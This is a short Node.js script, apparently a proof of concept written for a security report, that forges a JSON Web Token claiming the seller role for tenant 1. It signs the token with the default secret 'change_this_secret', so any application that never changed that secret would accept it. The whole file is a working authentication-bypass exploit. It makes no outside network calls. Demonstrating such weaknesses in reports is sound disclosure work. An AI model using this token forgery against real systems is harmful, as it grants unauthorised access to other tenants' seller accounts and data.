// Demo for the report: forge a seller token using the well-known default secret.
// Usage: node scripts/forge-token.js   (prints a token that claims role=seller, tenantId=1)
const jwt = require('jsonwebtoken');
console.log(jwt.sign({ id: 1, role: 'seller', tenantId: 1 }, 'change_this_secret', { expiresIn: '2h' }));
